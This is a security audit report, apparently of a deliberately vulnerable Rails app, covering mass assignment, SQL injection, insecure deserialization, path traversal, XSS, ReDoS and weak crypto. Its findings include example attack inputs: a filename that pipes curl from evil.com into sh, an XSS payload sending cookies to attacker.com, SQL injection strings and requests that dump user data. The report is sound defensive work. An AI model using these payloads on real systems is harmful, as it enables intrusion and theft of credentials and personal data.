
## Dockerfile

### [MEDIUM] No non-root user configured in container

- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```dockerfile
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The container runs entirely as root. If an attacker exploits a vulnerability in the application (e.g., RCE via a Rails deserialization or template injection flaw), they gain root privileges inside the container. This significantly increases the blast radius of a container escape or lateral movement attack. A `USER` directive (e.g., `RUN useradd -r appuser && USER appuser`) should be added to drop privileges.

---

### [MEDIUM] Unpinned system package versions

- **File**: `Dockerfile:2`
- **CWE**: CWE-1104
- **Evidence**:
```dockerfile
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: System packages are installed without version pinning. A future image rebuild could pull in a compromised or vulnerable version of `nodejs`, `libpq-dev`, or their transitive dependencies without any change to the Dockerfile. This undermines build reproducibility and makes it impossible to guarantee that a previously audited build remains secure. Additionally, `apt-get` lists are not cleaned (`rm -rf /var/lib/apt/lists/*`), leaving package metadata in the image that aids attacker reconnaissance.

---

### [LOW] `ADD` used instead of `COPY` for local files

- **File**: `Dockerfile:5-6,9`
- **CWE**: CWE-829
- **Evidence**:
```dockerfile
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
...
ADD . /myapp
```
- **Explanation**: `ADD` has implicit behaviors (automatic tar extraction, URL fetching) that `COPY` does not. If a malicious tarball named `Gemfile` or `Gemfile.lock` were introduced into the build context, `ADD` would silently extract it, potentially overwriting arbitrary paths in the image. While the practical risk is limited in a controlled CI/CD pipeline, using `COPY` is the secure-by-default practice and eliminates this class of build-time injection.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass Assignment via `to_unsafe_h` bypasses Strong Parameters

- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The `update_user` action explicitly converts permitted parameters into an unfiltered hash using `to_unsafe_h`, completely bypassing Rails' strong parameters protection. An attacker can supply any arbitrary attribute in the `params[:user]` payload—including `admin: true`, `role: "superadmin"`, or any other model attribute—allowing them to escalate privileges or modify sensitive fields that were never intended to be user-writable.

### [HIGH] Broken Access Control: Authentication Bypass via `admin_id` Parameter

- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-863
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
# ...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check is conditionally applied based on the value of `params[:admin_id]`. If an attacker sets `admin_id=1` in their request, `admin_param` evaluates to `false`, causing the `administrative` before_action to be skipped entirely. This allows any unauthenticated or non-admin user to access protected actions (e.g., `update_user`, `delete_user`) simply by manipulating a URL parameter.

### [MEDIUM] SQL Injection via User-Controlled Field Names

- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```ruby
def analytics
  if params[:field].nil?
    fields = "*"
  else
    fields = custom_fields.join(",")
  end
  # ...
  @analytics = Analytics.hits_by_ip(params[:ip], fields)
# ...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The `custom_fields` method extracts keys directly from user-supplied parameters (`params[:field].keys`) and joins them into a string that is passed to `Analytics.hits_by_ip`. If the `hits_by_ip` method interpolates this string into a SQL `SELECT` clause (e.g., `select #{fields}`), an attacker can inject arbitrary SQL through the field names (e.g., `field[1; DROP TABLE users--]=value`). Even if parameterized, using user input as column identifiers is inherently dangerous and often leads to injection or information disclosure.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated Arbitrary Model Access via `constantize`

- **File**: `app/controllers/api/v1/mobile_controller.rb:10` and `:17`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes) / CWE-284 (Improper Access Control)
- **Evidence**:
```ruby
# show action (line 10)
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json

# index action (line 17)
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: Authentication is explicitly skipped (`skip_before_action :authenticated`), and the `params[:class]` value is passed directly to `.constantize` with no allowlist or validation. An attacker can instantiate **any** model class in the application (e.g., `User`, `Admin`, `Account`, `Payment`, etc.) and retrieve **all records** via the `index` action or a **specific record** via the `show` action. This exposes all database contents—including sensitive fields like password hashes, PII, API keys, and tokens—to unauthenticated users.

**Exploit example:**
```
GET /api/v1/mobile?class=user          → dumps all users
GET /api/v1/mobile?class=payment       → dumps all payments
GET /api/v1/mobile/1?class=admin       → dumps admin record #1
```

---

### [HIGH] Broken Access Control — Authentication Bypass

- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The controller unconditionally skips authentication for all actions. Combined with the `constantize` vulnerability above, this means any unauthenticated remote attacker can access arbitrary model data. Even if the `mobile_request?` check passes, it only verifies the User-Agent string (trivially spoofed) or a session flag—neither constitutes real authentication.

---

### [MEDIUM] User-Agent Header Injection for Access Control Bypass

- **File**: `app/controllers/api/v1/mobile_controller.rb:30`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```ruby
request.user_agent =~ /ios|android/i
```
- **Explanation**: The `mobile_request?` guard relies solely on the `User-Agent` HTTP header, which is fully controlled by the client. Any attacker can set `User-Agent: iOS` to pass this check, making it useless as a security boundary. This is especially dangerous because it is the only gate protecting the unauthenticated `constantize` calls.

## app/controllers/application_controller.rb

### [CRITICAL] CSRF Protection Disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```ruby
#protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, disabling Cross-Site Request Forgery protection entirely. An attacker can craft a malicious page that, when visited by an authenticated user, performs state-changing actions (e.g., modifying data, deleting records, changing settings) on behalf of that user without their knowledge or consent.

---

### [HIGH] Open Redirect via Unvalidated `request.fullpath`
- **File**: `app/controllers/application_controller.rb:26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
def authenticated
   path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
   redirect_to path and reset_session if !current_user
end
```
- **Explanation**: The `request.fullpath` value is passed directly into `root_url(url:)` and then used in `redirect_to`. If the `root_url` helper incorporates the `url` parameter into the redirect target without validation, an attacker can craft a URL like `https://app.example.com/https://evil.com` to redirect unauthenticated users to an external malicious site after login. This can be used for phishing attacks.

---

### [HIGH] Host Header Injection in Mailer Configuration
- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-346
- **Evidence**:
```ruby
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: The `Host` header from the incoming request is used directly to configure the URL options for all outgoing emails. An attacker can send a request with a spoofed `Host` header (e.g., `Host: evil.com`). Any subsequent emails triggered by the application (password resets, notifications) will contain links pointing to the attacker's domain, enabling credential theft via phishing.

---

### [MEDIUM] Authentication Token Exposure via Cookie Without Security Flags
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
def current_user
  @current_user ||= (
    User.find_by(auth_token: cookies[:auth_token].to_s) ||
    User.find_by(id: session[:user_id].to_s)
  )
end
```
- **Explanation**: The application relies on a custom `auth_token` stored in a cookie for authentication. The controller does not enforce `Secure`, `HttpOnly`, or `SameSite` attributes on this cookie (no `set_cookie` with security flags is visible). Without `HttpOnly`, the token is accessible via JavaScript (XSS can steal it). Without `Secure`, it can be transmitted over unencrypted HTTP. Without `SameSite`, it is sent on cross-site requests, compounding the disabled CSRF protection.

---

### [MEDIUM] Stored XSS via Unsanitized `sanitize_font` Helper
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```ruby
def sanitize_font(css)
  css
end
```
- **Explanation**: The `sanitize_font` method is exposed as a `helper_method` (line 4) but performs no sanitization—it returns the input CSS string verbatim. If user-supplied input is passed through this helper and rendered in a view (e.g., inside a `<style>` tag or `style` attribute), an attacker can inject arbitrary JavaScript via CSS expressions, `url(javascript:...)`, or similar vectors, resulting in stored or reflected XSS.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary Class Instantiation via `constantize` on User Input

- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: The `params[:type]` value comes directly from user input and is passed to Ruby's `constantize`, which resolves any Ruby constant by name. An attacker can supply **any** class name (e.g., `Kernel`, `File`, `OpenStruct`, or any application class) and the application will instantiate it with the attacker-controlled `path` argument. This can lead to:
  - **Arbitrary file reads**: Supplying a class like `File` with a path like `/etc/passwd` or `config/database.yml`.
  - **Remote Code Execution**: If any class in the loaded application (gems included) has a constructor with dangerous side effects, the attacker can trigger it. For example, classes that execute system commands, open network connections, or write files in their `initialize` method.
  - **Information disclosure**: Instantiating classes that expose internal state or secrets.

---

### [CRITICAL] Path Traversal in File Download

- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `params[:name]` parameter is used directly as a file path with no sanitization or validation. An attacker can supply directory traversal sequences such as `../../../config/secrets.yml` or `../../../config/database.yml` to read arbitrary files from the server's filesystem. Combined with the `constantize` vulnerability above, this allows reading any file accessible to the application process.

---

### [HIGH] Reflected Cross-Site Scripting (XSS) via File Extension

- **File**: `app/controllers/benefit_forms_controller.rb:40`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```ruby
flash.now[:error] = "Invalid file type. Accepted formats: PDF, DOC, DOCX, JPG, PNG. You uploaded: #{file_extension}"
```
- **Explanation**: The `file_extension` is derived from the user-supplied `file.original_filename` (line 37). While `.downcase` is applied, no HTML sanitization is performed. If the flash message is rendered without proper HTML escaping in the view (common with `raw` or `html_safe`), an attacker can craft a filename containing JavaScript (e.g., `malicious<img src=x onerror=alert(1)>.xyz`) to achieve reflected XSS. Even with default Rails escaping, if any part of the view uses `raw()` on flash messages, this becomes exploitable.

---

### [MEDIUM] Information Disclosure via Exception Message Leakage

- **File**: `app/controllers/benefit_forms_controller.rb:61`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```ruby
rescue => e
  flash[:error] = "Failed to upload file: #{e.message}"
end
```
- **Explanation**: The raw exception message is displayed directly to the user. Exception messages can contain sensitive internal details such as file system paths, database connection strings, stack trace fragments, or internal class/method names. An attacker can use this information to aid further attacks (e.g., understanding the server's directory structure for the path traversal attack above).

---

### [MEDIUM] Sensitive Files Stored in Publicly Accessible Directory

- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-549 (Missing Cache/Authorization Controls)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded user files are stored under `public/data/`, which in a standard Rails deployment is served directly by the web server (e.g., Nginx) without passing through application-level authentication or authorization. Any unauthenticated user who discovers or guesses a filename can download the file directly via `GET /data/<filename>`, completely bypassing the `download` controller action and any access controls it might enforce.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via `Marshal.load`

- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` value comes directly from user-controlled input (HTTP request parameters). An attacker can craft a malicious Base64-encoded serialized Ruby object that, when deserialized by `Marshal.load`, executes arbitrary code on the server. This is a well-known Ruby deserialization RCE vector. An attacker constructs a payload using gadget chains (e.g., leveraging `IO`, `Tempfile`, or custom classes with `init_with`/`marshal_load` methods) to achieve remote code execution with the privileges of the application server.

---

### [HIGH] Stored Cross-Site Scripting (XSS) via `html_safe` on User Input

- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `params[:email]` value is interpolated directly into a string that is then marked as `html_safe`, which disables Rails' automatic HTML escaping. An attacker can supply an email parameter containing malicious JavaScript (e.g., `<script>alert(document.cookie)</script>`). When the flash message is rendered in the view, the script executes in the victim's browser, enabling session hijacking, credential theft, or defacement.

---

### [HIGH] Predictable Password Reset Token Using MD5 of Email

- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-916
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The password reset token is composed of the user's numeric ID and the MD5 hash of their email address. Both components are either public knowledge (user IDs are sequential) or easily guessable (email addresses are often known or can be enumerated). An attacker who knows a target's email address can compute the token offline without access to the email inbox, then use it to reset the target's password. Additionally, MD5 is cryptographically broken and unsuitable for security-sensitive token generation.

---

### [MEDIUM] Broken Access Control — No Token Validation Before Password Reset

- **File**: `app/controllers/password_resets_controller.rb:5-16`
- **CWE**: CWE-862
- **Evidence**:
```ruby
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
- **Explanation**: The `reset_password` action does not validate any token or proof of email ownership before resetting the password. It relies solely on the serialized `params[:user]` object (which, aside from being a deserialization vulnerability, could potentially be forged or replayed). There is no check that the user actually clicked a link sent to their email, no expiration, and no single-use enforcement. An attacker who obtains or can construct a valid serialized user object can reset any account's password without authorization.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) in `destroy` action
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
  def destroy
    pay = Pay.find_by_id(params[:id])
    if pay.present? and pay.destroy
      flash[:success] = "Successfully Deleted Entry"
    else
      flash[:error] = "Unable to process that request at this time"
    end
    redirect_to user_pay_index_path
  end
```
- **Explanation**: The `destroy` action looks up a `Pay` record by the user-supplied `params[:id]` without verifying that the record belongs to `current_user`. Any authenticated user can delete another user's payment record by supplying an arbitrary `id` value (e.g., by enumerating IDs or intercepting a request). The fix is to scope the lookup to the current user, e.g., `current_user.pay.find_by_id(params[:id])` or `Pay.find_by_id(params[:id]).tap { |p| authorize! :destroy, p }`.

---

### [HIGH] Unrestricted Decryption Oracle
- **File**: `app/controllers/pay_controller.rb:38`
- **CWE**: CWE-326
- **Evidence**:
```ruby
  def decrypted_bank_acct_num
    decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
    respond_to do |format|
      format.json { render json: {account_num: decrypted || "No Data" } }
    end
  end
```
- **Explanation**: This endpoint accepts an arbitrary ciphertext via `params[:value_to_decrypt]` and returns the plaintext without any authorization check that the requesting user owns the corresponding record. An attacker can use this as a decryption oracle—submitting any encrypted value (e.g., another user's bank account number obtained from a database dump, API response, or other source) and receiving the decrypted plaintext. The action should verify that the ciphertext belongs to the current user's payment record before decrypting.

---

### [MEDIUM] Missing Input Validation on Sensitive Financial Fields
- **File**: `app/controllers/pay_controller.rb:9`
- **CWE**: CWE-20
- **Evidence**:
```ruby
    pay = Pay.new(
      bank_account_num: params[:bank_account_num],
      bank_routing_num: params[:bank_routing_num],
      percent_of_deposit: params[:dd_percent],
      user_id: current_user.id
    )
```
- **Explanation**: `bank_account_num`, `bank_routing_num`, and `dd_percent` are passed directly from user input with no server-side validation or sanitization at the controller level. A malicious user can submit arbitrarily long strings, non-numeric values for `dd_percent`, or malformed account/routing numbers. If model-level validations are absent or insufficient, this can lead to data corruption, stored XSS (if the values are later rendered in a view), or business-logic abuse (e.g., setting `dd_percent` to an extreme value).

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via Unvalidated `url` Parameter

- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
# ...
redirect_to path
```
- **Explanation**: The `url` parameter from user input is passed directly to `redirect_to` without any validation. An attacker can craft a login URL like `/login?url=https://evil.example.com` to redirect a victim to a malicious site immediately after they authenticate. This is commonly used in phishing attacks—the user logs in on the legitimate site and is then silently redirected to a convincing fake page that harvests credentials or delivers malware.

---

### [MEDIUM] Authentication Token Stored in Unprotected Permanent Cookie

- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The `cookies.permanent` API in Rails does **not** set the `HttpOnly` or `Secure` flags by default. This means the long-lived authentication token is accessible to JavaScript (vulnerable to theft via XSS) and can be transmitted over unencrypted HTTP connections (vulnerable to interception via network sniffing). An attacker who obtains this token gains persistent access to the user's account.

---

### [MEDIUM] Unhandled `NameError` on Failed Authentication (Information Leak / DoS)

- **File**: `app/controllers/sessions_controller.rb:28`
- **CWE**: CWE-391
- **Evidence**:
```ruby
begin
  user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
  # ...
else
  flash[:error] = e.message   # <-- `e` is undefined if no exception was raised
  render "sessions/new"
end
```
- **Explanation**: If `User.authenticate` returns `nil`/`false` **without** raising a `RuntimeError`, the local variable `e` is never assigned. The `else` branch then references `e.message`, which raises a Ruby `NameError`. In debug mode this leaks internal stack traces and source code; in production it results in a 500 error, degrading availability. Additionally, the `rescue` block silently swallows the exception, making legitimate authentication failures invisible to monitoring/logging.

## app/controllers/tutorials_controller.rb

### [HIGH] Regular Expression Denial of Service (ReDoS) in `redos_username`
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
    def redos_username
      username = params[:username]

      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
      # This is the canonical ReDoS example
      username_pattern = /^(a+)+$/

      begin
        start_time = Time.now
        is_valid = username =~ username_pattern
```
- **Explanation**: The regular expression `/^(a+)+$/` contains nested quantifiers (`(a+)+`), which is the canonical example of a pattern susceptible to catastrophic backtracking. An attacker can send a crafted `username` parameter consisting of many `a` characters followed by a non-matching character (e.g., `aaaaaaaaaaaaaaaaaaaaaaab`). The regex engine will attempt exponentially many ways to partition the `a` characters among the inner and outer `+` quantifiers before failing. Although Rails 8 sets a default `Regexp.timeout` of 1 second, the attacker can still tie up a server thread for that duration per request. By sending many concurrent requests, an attacker can exhaust the application's thread pool and cause a denial of service.

---

### [MEDIUM] Regular Expression Denial of Service (ReDoS) in `redos_email`
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
      email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
```
- **Explanation**: This email validation regex contains overlapping character classes with quantifiers (e.g., `[a-zA-Z0-9_\-\.]+` followed by `@`, and `([a-zA-Z0-9\-]+\.)+`). When a long, non-matching email string is supplied via the `email` parameter, the regex engine can enter catastrophic backtracking as it tries different ways to match the overlapping character classes. While the backtracking complexity is lower than the `(a+)+` case, it is still exploitable to cause measurable CPU consumption per request. Combined with concurrent requests, this can degrade application availability.

---

### [MEDIUM] Information Leakage of Internal Timing Data
- **File**: `app/controllers/tutorials_controller.rb:30`
- **CWE**: CWE-209
- **Evidence**:
```ruby
        render json: {
          valid: is_valid.present?,
          time_elapsed: elapsed_time,
          message: "Email validation completed"
        }
```
- **Explanation**: The `redos_email`, `redos_username`, and `redos_email_safe` endpoints all return the `time_elapsed` value in the JSON response. This leaks internal server-side processing time to the attacker, which can be used to: (1) confirm that a ReDoS payload is having an effect, enabling fine-tuning of attack strings; (2) infer server load and resource availability; (3) perform timing side-channel analysis against other server-side operations. The same pattern appears at lines 64 and 92.

---

### [MEDIUM] Authentication Bypass on All Tutorials Controller Actions
- **File**: `app/controllers/tutorials_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```ruby
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: The controller skips both the `:has_info` and `:authenticated` before-action filters, making every action in this controller—including `redos_email`, `redos_username`, `supply_chain`, and `check_dependencies`—accessible to unauthenticated users. While some endpoints may be intentionally public, the ReDoS-vulnerable endpoints and the `supply_chain` endpoint (which discloses internal architecture details, dependency versions, and security posture) should not be publicly accessible. An unauthenticated attacker can freely probe and exploit the ReDoS vulnerabilities and gather reconnaissance information about the application's supply chain without needing any credentials.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in User Lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `params[:user][:id]` value is interpolated directly into a raw SQL query string without sanitization or parameterization. An attacker can inject arbitrary SQL through the `user[id]` parameter (e.g., `' OR 1=1 --`), allowing them to read, modify, or delete arbitrary database records, or potentially escalate privileges by targeting a different user's record.

---

### [CRITICAL] Privilege Escalation via Mass Assignment
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: The `permit!` method allows **all** attributes to be mass-assigned during user creation (line 11). An attacker can include `admin: true` (or any other sensitive column) in the signup form payload, granting themselves administrative privileges upon account creation.

---

### [HIGH] Insecure Direct Object Reference (IDOR) — Unauthorized User Update
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action looks up a user by the client-supplied `params[:user][:id]` without verifying that the ID belongs to the currently authenticated user (`current_user`). Any authenticated user can modify **any other user's** account (email, name, and even admin flag) by simply changing the `user[id]` parameter in their request.

---

### [HIGH] Privilege Escalation via Permitted `admin` Attribute in Update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `:admin` attribute is explicitly permitted in the update parameters. A non-admin user can escalate their own privileges (or another user's) to admin by including `user[admin]=true` in the update request, bypassing any intended access-control restrictions.

---

### [MEDIUM] Mass Assignment on User Creation
- **File**: `app/controllers/users_controller.rb:11`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user = User.new(user_params)
```
- **Explanation**: Combined with `permit!` in `user_params`, this allows an attacker to set **any** model attribute during registration — including `admin`, `role`, `confirmed_at`, or any other sensitive field — without restriction. This is the entry point for the privilege escalation described above.

## app/controllers/work_info_controller.rb

### [MEDIUM] Missing Authorization / Insecure Direct Object Reference (IDOR)

- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-862
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The `index` action looks up a user by the `user_id` parameter but never verifies that the currently authenticated user is authorized to view that user's work information. Any authenticated user can supply an arbitrary `user_id` in the request to access another user's work info page. The only check performed is whether the user exists and is not an admin — there is no ownership or role-based authorization check (e.g., `@user == current_user` or a policy check). An attacker can enumerate `user_id` values to view other users' work information.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection

- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The `file.original_filename` value originates from the user-supplied upload and is interpolated directly into a shell command string passed to `system`. An attacker can craft a filename containing shell metacharacters (e.g., `report.pdf; curl http://evil.com|sh #`) to inject and execute arbitrary operating-system commands with the privileges of the application server.

---

### [CRITICAL] Path Traversal via Unsanitized Filename

- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is taken directly from the multipart upload header without any sanitization. An attacker can supply a filename containing directory-traversal sequences (e.g., `../../../config/database.yml` or `../../app/views/layouts/application.html.erb`) to write arbitrary files anywhere on the filesystem that the application process can access, potentially overwriting application code, configuration, or planting a web shell.

---

### [HIGH] Unrestricted File Upload (No Extension or Content Validation)

- **File**: `app/models/benefits.rb:4`
- **CWE**: CWE-434
- **Evidence**:
```ruby
def self.save(file, backup = false)
  data_path = Rails.root.join("public", "data")
  full_file_name = "#{data_path}/#{file.original_filename}"
  f = File.open(full_file_name, "wb+")
  f.write file.read
  f.close
```
- **Explanation**: The method writes any uploaded file into the `public/data` directory with no validation of file extension, MIME type, or content. Because the file is stored under `public/`, it is directly accessible via the web server. An attacker can upload a malicious file (e.g., an HTML file for stored XSS, or a server-side script if the web server is misconfigured) and then access it at a predictable URL.

## app/models/user.rb

### [CRITICAL] Use of Broken Cryptographic Hash (MD5) for Password Storage
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-327
- **Evidence**:
```ruby
    self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: The application uses MD5 to hash user passwords. MD5 is a fast, cryptographically broken hash function that is unsuitable for password storage. It is vulnerable to collision attacks and can be reversed almost instantly using rainbow tables or brute-force attacks on modern GPUs. This exposes all user passwords if the database is compromised.

### [CRITICAL] User Enumeration via Exception Handling
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```ruby
    raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: The `authenticate` method raises a specific exception message if the email address is not found in the database. An attacker can automate requests to this method to determine which email addresses are registered in the system, facilitating targeted phishing or credential stuffing attacks.

### [HIGH] Predictable Authentication Token Generation
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```ruby
      self[column] = Encryption.encrypt_sensitive_value(self.id)
```
- **Explanation**: The `auth_token` is generated by encrypting the user's sequential ID. If the encryption key is static or weak, or if the encryption algorithm is deterministic (e.g., ECB mode), an attacker can predict valid tokens for other users or reverse-engineer the user IDs. This leads to a complete breakdown of the authentication mechanism.

### [MEDIUM] Weak Password Policy
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521
- **Evidence**:
```ruby
                       length: {within: 6..40},
```
- **Explanation**: The application enforces a minimum password length of only 6 characters. This is significantly below modern security standards (NIST recommends at least 8, preferably longer) and makes the system highly susceptible to brute-force and dictionary attacks, especially given the weak hashing algorithm used.

## app/models/work_info.rb

### [CRITICAL] Sensitive Data (SSN) Stored in Plaintext Due to Disabled Encryption

- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```ruby
  #before_save :encrypt_ssn
```
- **Explanation**: The `before_save` callback that encrypts the SSN is commented out. This means every time a `WorkInfo` record is saved, the SSN is persisted in the database in plaintext. An attacker with database read access (e.g., via SQL injection, backup leak, or insider threat) can directly read all Social Security Numbers without needing to break any encryption.

---

### [HIGH] Unauthenticated/AEAD Cipher Mode (AES-256-CBC) Without Integrity Protection

- **File**: `app/models/work_info.rb:40`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```ruby
  def cipher_type
    "aes-256-cbc"
  end
```
- **Explanation**: The code uses AES-256-CBC, which provides confidentiality but no integrity or authenticity. An attacker with write access to the database (or who can perform a padding-oracle attack via `decrypt_ssn`) can tamper with the ciphertext. The application should use an AEAD mode such as `aes-256-gcm` to ensure both confidentiality and integrity of the encrypted SSN.

---

### [MEDIUM] Encryption Key Truncated to 32 Characters (Potential Weak Key)

- **File**: `app/models/work_info.rb:15`
- **CWE**: CWE-326 (Inadequate Encryption Strength)
- **Evidence**:
```ruby
  aes.key = key[0..31]
```
- **Explanation**: The key is sliced to the first 32 characters (`key[0..31]`). If the `KEY` constant is shorter than 32 characters, the resulting key will be even shorter than the 256 bits required by `aes-256-cbc`, causing OpenSSL to either raise an error or (in some bindings) pad with null bytes, drastically weakening the key. Even if `KEY` is exactly 32 characters, using raw characters (rather than a proper KDF-derived key) may reduce effective entropy. An attacker could brute-force or guess the key more easily if it has low entropy.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored Cross-Site Scripting (XSS) via `html_safe`

- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: The application explicitly marks the `current_user.first_name` attribute as safe HTML using `.html_safe`, which bypasses Rails' automatic HTML escaping. If an attacker can control the `first_name` value (e.g., by registering a new account or updating their profile with a malicious payload like `<script>document.location='https://attacker.com/?c='+document.cookie</script>`), the script will be rendered and executed in the browser of any user who views this header (including the attacker themselves or administrators). This allows for session hijacking, defacement, or performing actions on behalf of the victim.

## app/views/sessions/new.html.erb

